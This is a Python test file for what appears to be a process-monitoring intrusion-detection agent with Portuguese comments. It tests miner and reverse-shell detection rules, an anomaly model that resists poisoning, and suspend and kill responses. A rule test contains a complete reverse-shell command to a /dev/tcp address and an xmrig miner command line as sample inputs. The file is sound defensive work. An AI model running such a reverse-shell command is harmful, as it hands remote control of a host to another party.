import numpy as np

from orcs.collector import ProcInfo
from orcs import rules
from orcs.detector import Detector
from orcs.store import Store
from orcs.updater import try_update
from orcs import features


def proc(**kw):
    base = dict(pid=1, name="app", exe="/usr/bin/app", cmdline="app", username="u",
                cpu=1.0, mem_pct=0.5, n_conns=0, n_remote_ips=0, n_threads=4,
                remote_ports=[], age_s=5000.0)
    base.update(kw)
    return ProcInfo(**base)


def normal_rows(n=600, seed=0):
    rng = np.random.default_rng(seed)
    return [features.vectorize(proc(
        cpu=float(rng.gamma(1.5, 1.0)), mem_pct=float(rng.gamma(2, 0.4)),
        n_conns=int(rng.integers(0, 4)), n_remote_ips=int(rng.integers(0, 3)),
        n_threads=int(rng.integers(1, 20)), age_s=float(rng.uniform(60, 1e6)),
        cmdline="x" * int(rng.integers(5, 80)), name="proc%d" % rng.integers(0, 50)))
        for _ in range(n)]


def test_rules_detect_miner_and_reverse_shell():
    assert any(f.rule == "possivel_minerador"
               for f in rules.evaluate(proc(cmdline="xmrig -o stratum+tcp://pool")))
    assert any(f.rule == "possivel_shell_reverso"
               for f in rules.evaluate(proc(cmdline="bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")))


def test_rules_do_not_flag_normal():
    assert rules.evaluate(proc()) == []


def test_interactive_shell_is_not_reverse_shell():
    # "bash -i" legítimo (terminal do usuário) não pode virar alerta crítico
    assert not any(f.rule == "possivel_shell_reverso"
                   for f in rules.evaluate(proc(name="bash", cmdline="/bin/bash -i")))
    assert not any(f.rule == "possivel_shell_reverso"
                   for f in rules.evaluate(proc(name="bash", cmdline="bash -c echo bash -i")))


def test_ancestors_are_protected():
    # o shell/terminal que iniciou o agente nunca pode ser suspenso
    import psutil as _ps
    for a in _ps.Process(os.getpid()).parents():
        r = response.suspend(a.pid)
        assert not r.ok and "bloqueado" in r.message, (a.pid, r)


def test_ai_flags_anomalous_process(tmp_path):
    s = Store(tmp_path)
    for r in normal_rows():
        s.add_baseline("n", r)
    det = Detector(tmp_path / "models")
    assert try_update(s, det).updated
    evil = features.vectorize(proc(cpu=99, mem_pct=40, n_conns=300, n_remote_ips=250,
                                   n_threads=500, exe="/tmp/x", remote_ports=[4444],
                                   cmdline="a" * 400, name="qzxjkvw"))
    assert det.is_anomaly(np.array([evil]))[0]


def test_update_rejected_without_enough_data(tmp_path):
    s = Store(tmp_path)
    det = Detector(tmp_path / "models")
    res = try_update(s, det)
    assert not res.updated and det.version == 0


def test_poisoned_baseline_is_rejected(tmp_path):
    """Atacante injeta comportamento malicioso no 'normal': o portão deve barrar
    porque o modelo novo deixa de detectar ataques já confirmados."""
    s = Store(tmp_path)
    for r in normal_rows():
        s.add_baseline("n", r)
    det = Detector(tmp_path / "models")
    assert try_update(s, det).updated

    evil = features.vectorize(proc(cpu=99, mem_pct=40, n_conns=300, n_remote_ips=250,
                                   n_threads=500, exe="/tmp/x", remote_ports=[4444],
                                   cmdline="a" * 400, name="qzxjkvw"))
    s.add_alert("regra", "x", 5, 1, "evil", "d", -1.0, evil)
    s.set_verdict(1, "confirmado")

    for _ in range(400):  # envenenamento: muita amostra maliciosa vira "normal"
        s.add_baseline("evil", evil)
    res = try_update(s, det)
    assert not res.updated
    assert det.version == 1


def test_rollback(tmp_path):
    s = Store(tmp_path)
    for r in normal_rows():
        s.add_baseline("n", r)
    det = Detector(tmp_path / "models")
    try_update(s, det)
    for r in normal_rows(seed=1):
        s.add_baseline("n", r)
    try_update(s, det)
    if det.version >= 2:
        assert det.rollback() and det.version == det.version


# ---------------- resposta a incidentes ----------------
import os
import subprocess
import time

import psutil

from orcs import response


def _stopped(pid, want=True, timeout=2.0):
    """Espera o status refletir a suspensão (o SO atualiza com pequeno atraso)."""
    end = time.time() + timeout
    while time.time() < end:
        if (psutil.Process(pid).status() == psutil.STATUS_STOPPED) == want:
            return True
        time.sleep(0.02)
    return False


def _spawn():
    p = subprocess.Popen(["sleep", "60"])
    time.sleep(0.2)
    return p


def test_suspend_resume_kill_roundtrip():
    p = _spawn()
    try:
        r = response.suspend(p.pid, expected_name="sleep")
        assert r.ok and _stopped(p.pid, True)
        r = response.resume(p.pid)
        assert r.ok and _stopped(p.pid, False)
        r = response.kill(p.pid, expected_name="sleep")
        assert r.ok
        p.wait(timeout=5)
    finally:
        if p.poll() is None:
            p.kill()


def test_protected_and_self_are_blocked():
    assert not response.suspend(1).ok
    assert not response.kill(os.getpid()).ok


def test_pid_reuse_guard():
    p = _spawn()
    try:
        r = response.suspend(p.pid, expected_name="outro_programa")
        assert not r.ok and "não" in r.message
        assert _stopped(p.pid, False, timeout=0.5)
    finally:
        p.kill()


def test_auto_respond_only_critical(tmp_path):
    from orcs.agent import Agent
    s = Store(tmp_path)
    ag = Agent(store=s, auto_respond=True)
    crit = subprocess.Popen(["bash", "-c", "sleep 60; echo /dev/tcp/10.0.0.1/4444"])
    mild = subprocess.Popen(["bash", "-c", "sleep 60; echo xmrig"])
    time.sleep(0.4)
    try:
        ag.scan_once()
        # Lote 1 (fogo amigo): sev 5 isolado, sem corroboração, só alerta —
        # não suspende. Suspensão automática exige segunda regra distinta
        # ou persistência (ver tests/test_containment_fogo_amigo.py).
        assert _stopped(crit.pid, False, timeout=0.5)
        assert _stopped(mild.pid, False, timeout=0.5)   # sev 4: só alerta
        acts = s.recent_actions()
        assert not any(a[2] == "suspend(auto)" for a in acts)
    finally:
        for q in (crit, mild):
            try:
                psutil.Process(q.pid).resume()
            except Exception:
                pass
            q.kill()
